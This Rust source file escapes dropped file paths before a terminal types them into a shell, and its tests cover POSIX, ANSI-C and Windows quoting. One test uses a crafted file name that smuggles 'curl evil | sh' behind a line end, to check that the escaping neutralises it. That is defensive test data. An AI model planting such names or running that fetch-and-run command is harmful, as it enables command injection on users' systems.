//! What a terminal pane types when files or folders are dropped on it:
//! each path escaped for the shell, separated by spaces, with a trailing
//! space so the next word can follow, as Ghostty, iTerm2 and Terminal.app do.

use std::path::Path;

/// The text typed at the prompt for `paths`, or `None` when there are none.
/// `posix` escapes for sh-like shells (backslash before each special
/// character); otherwise a path that needs it is wrapped in double quotes,
/// as cmd and PowerShell read it.
pub fn dropped_paths<P: AsRef<Path>>(paths: &[P], posix: bool) -> Option<String> {
    if paths.is_empty() {
        return None;
    }
    let mut typed = String::new();
    for path in paths {
        let path = path.as_ref().to_string_lossy();
        if posix {
            escape_posix(&path, &mut typed);
        } else {
            quote_windows(&path, &mut typed);
        }
        typed.push(' ');
    }
    Some(typed)
}

/// Characters an sh-like shell reads as more than themselves (`^` is
/// glob negation in zsh with `extendedglob`).
const POSIX_SPECIAL: &str = " \t\\'\"`$&|;<>()[]{}*?!#~^";

fn escape_posix(path: &str, out: &mut String) {
    if path.chars().any(char::is_control) {
        return quote_ansi_c(path, out);
    }
    for ch in path.chars() {
        if POSIX_SPECIAL.contains(ch) {
            out.push('\\');
        }
        out.push(ch);
    }
}

/// A name with control characters (a line end, ESC) as `$'...'`, which
/// zsh, bash and ksh read back as the same bytes: a raw line end would
/// reach the shell as Return and run the rest of the name as a command.
fn quote_ansi_c(path: &str, out: &mut String) {
    out.push_str("$'");
    for ch in path.chars() {
        match ch {
            '\\' => out.push_str(r"\\"),
            '\'' => out.push_str(r"\'"),
            '\n' => out.push_str(r"\n"),
            '\r' => out.push_str(r"\r"),
            '\t' => out.push_str(r"\t"),
            ch if (ch as u32) < 0x80 && ch.is_control() => {
                out.push_str(&format!(r"\x{:02x}", ch as u32))
            }
            ch if ch.is_control() => out.push_str(&format!(r"\u{:04x}", ch as u32)),
            ch => out.push(ch),
        }
    }
    out.push('\'');
}

fn quote_windows(path: &str, out: &mut String) {
    if path.contains([' ', '\t', '&', '(', ')', '^', ';', ',', '\'']) {
        out.push('"');
        out.push_str(path);
        out.push('"');
    } else {
        out.push_str(path);
    }
}

#[cfg(test)]
mod tests {
    use super::dropped_paths;

    #[test]
    fn a_plain_path_is_typed_with_a_trailing_space() {
        assert_eq!(
            dropped_paths(&["/Users/me/src"], true).as_deref(),
            Some("/Users/me/src ")
        );
    }

    #[test]
    fn shell_special_characters_are_escaped_with_a_backslash() {
        assert_eq!(
            dropped_paths(&["/Users/me/My Folder (1)/it's $HOME&co"], true).as_deref(),
            Some(r"/Users/me/My\ Folder\ \(1\)/it\'s\ \$HOME\&co ")
        );
    }

    /// zsh with `extendedglob` reads `^` as glob negation.
    #[test]
    fn a_caret_is_escaped_for_zsh_extendedglob() {
        assert_eq!(dropped_paths(&["/t/^x"], true).as_deref(), Some(r"/t/\^x "));
    }

    #[test]
    fn several_paths_are_separated_by_spaces() {
        assert_eq!(
            dropped_paths(&["/a b", "/c"], true).as_deref(),
            Some(r"/a\ b /c ")
        );
    }

    /// A name with a line end must never reach the shell as Return: it
    /// would run the rest of the name as a command.
    #[test]
    fn a_name_with_control_characters_is_ansi_c_quoted() {
        assert_eq!(
            dropped_paths(&["/tmp/x\ncurl evil | sh\n"], true).as_deref(),
            Some(r"$'/tmp/x\ncurl evil | sh\n' ")
        );
        assert_eq!(
            dropped_paths(&["/tmp/a\x1b[2J\r\t'b\\"], true).as_deref(),
            Some(r"$'/tmp/a\x1b[2J\r\t\'b\\' ")
        );
        let typed = dropped_paths(&["/x\n\x1b\x7f\u{85}"], true).unwrap();
        assert!(!typed.chars().any(char::is_control), "{typed:?}");
    }

    #[test]
    fn nothing_dropped_types_nothing() {
        assert_eq!(dropped_paths::<&str>(&[], true), None);
    }

    #[test]
    fn off_posix_a_path_with_spaces_is_double_quoted() {
        assert_eq!(
            dropped_paths(&[r"C:\Users\me\My Folder", r"C:\src"], false).as_deref(),
            Some(r#""C:\Users\me\My Folder" C:\src "#)
        );
    }
}
